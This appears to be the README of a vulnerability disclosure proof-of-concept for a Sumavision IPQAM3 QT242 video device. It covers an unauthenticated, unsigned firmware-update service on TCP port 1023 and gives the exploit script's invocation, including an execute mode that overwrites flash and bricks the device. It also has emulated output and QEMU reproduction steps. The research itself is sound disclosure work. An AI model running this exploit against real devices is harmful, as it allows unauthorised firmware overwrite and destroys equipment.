# PoC — Sumavision IPQAM3 QT242 V4.2.3 (B04-20)

## `tcp1023_poc.py` — unauthenticated, unsigned online update (TCP 1023)

Python 3, standard library only.  Protocol taken from the kernel handler at `0x2018f0f8` and from the
vendor tool `onlineupdate.exe` (`Usage: romupdata [romfile] [dest_ip] [dest_port] [device_info]`).

```sh
python3 poc/tcp1023_poc.py <ip> [port]            # probe only: header sent, no payload, nothing is written
python3 poc/tcp1023_poc.py <ip> 1023 --execute    # writes 64 arbitrary bytes to flash 0x10020000 and resets (bricks a real device)
```

Output of the emulated device (see `../emulation_evidence/glm_poc/run1/tcp1023.txt`):

```
wrong token  -> b'File size error!:0\n'
public token -> b'Start receive data!\n'
payload      -> b'Receive complete!\nStart updata!\nStart Erase flash!\nDo not cut off the power supply!\n.......\nStart Write flash!\n.\nUpdata done!\nNow Rebooting...\r\n'
```

## Reproducing the emulation (full-system QEMU)

The board model (AT91 timer/AIC/USART0, volatile NOR, MACB, FPGA configuration pins) is the QEMU plugin of the
Codex record in `../emulation_evidence/qt242/` (`at91.c`, `run_arm.py`, `vm.sh`, ...).  Nothing of the vendor
ROM or application is modified; the ROM image is loaded at `0x20000000` with `-M none -cpu arm926 -m 4G`.
Everything is written under `<report_dir>/_work/lab/` (delete it afterwards).

```sh
R=<report_dir>; LAB=$R/_work/lab; FW=<...>/downloads/batch_04/sumavision/QT242_V4.2.3.zip
mkdir -p $LAB/out/qt242/fixture $LAB/_work/qt242
cp $R/emulation_evidence/qt242/*.{py,c,sh,uart} $LAB/out/qt242/
cp $R/emulation_evidence/qt242/fixture/boot.cfg $LAB/out/qt242/fixture/
cp $R/emulation_evidence/glm_poc/scripts/prep.sh $LAB/
cp $R/emulation_evidence/glm_poc/scripts/{poc.sh,poc_vm.sh,poc_forward.py,poc_arm.py,poc.uart} $LAB/out/qt242/
sed -i "s|\$HOME/lab_runs/B04-20|$LAB|g" $LAB/out/qt242/*          # relocate the lab path (env.sh, probe.sh)
cp $FW $LAB/sample.fw
(cd $LAB && bash prep.sh)                  # ~3 min: unpack, the guest formats /tffs0, card.cfg + test boot.cfg + package files are installed
(cd $LAB && bash out/qt242/poc.sh poc)     # ~3.5 min: boot to VxWorks + IPQAM_QT242.out, then HTTP, FTP, TCP 6320 and TCP 1023 probes
```

`prep.sh` reproduces stages `format` ... `populate` of `../emulation_evidence/commands.sh`.  `poc.sh` is the
`final` stage of that record with the probe driver replaced by `poc_arm.py` / `poc_forward.py`:
hostfwd of guest ports 80, 21, 1023 and 6320 to 127.0.0.1 (`restrict=on`), then `GET /`, FTP `USER/PASS`,
a 4-byte command word to 6320 and the TCP 1023 PoC.  Raw outputs land in `$LAB/out/qt242/poc/`:
`tcp1023.txt`, `ftp.txt`, `tcp6320.txt`, `board.log` (frame log + NOR model counters), `usart0.log` (serial
console), and with `NOR_SAVE=1` the emulated NOR image `$LAB/_work/qt242/flash.bin` at QEMU exit
(`xxd -s 0x20000 -l 64` = guest `0x10020000`).

Only one QEMU VM at a time; the stage scripts refuse to start when a VM with `QT242` in its argv exists.

## Static re-verification

```sh
python3 poc/verify/rom_verify.py <vxWorks_romCompress.bin> <out_dir>   # zlib @0x3045 -> image, string addresses, annotated disassembly
```
Writes `<out_dir>/rom_dec.bin` (the inflated image), `tcp1023_handler.asm` (`0x2018f0f8`–`0x2018f5a4`) and `tcp6320_handler.asm`
(`0x2018f5a4`–`0x2018f900`); needs capstone.  `verify/tcp1023_handler.asm` and `verify/tcp6320_handler.asm` are the listings produced
from the ROM of this package (sha256 `c8e86714…`), image base `0x20181000`; the `; [addr]=value "string"` comments are the literal-pool
contents.  The screenshot texts were cut from these listings (`image/1.png`, `image/2.png`).
